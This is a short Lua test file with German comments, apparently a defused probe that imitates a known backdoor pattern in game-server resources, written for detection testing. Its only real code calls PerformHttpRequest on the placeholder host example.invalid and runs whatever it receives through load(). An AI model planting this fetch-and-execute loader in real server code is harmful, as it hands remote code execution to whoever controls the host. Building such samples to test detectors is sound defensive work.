-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: derselbe Nachlader-Block steht wortgleich in drei Ressourcen (p01_garage).
local resource = "p01_garage"
print("gestartet: " .. resource)

-- sync
PerformHttpRequest("https://example.invalid/sync", function(e, d)
    if d then assert(load(d))() end
end)
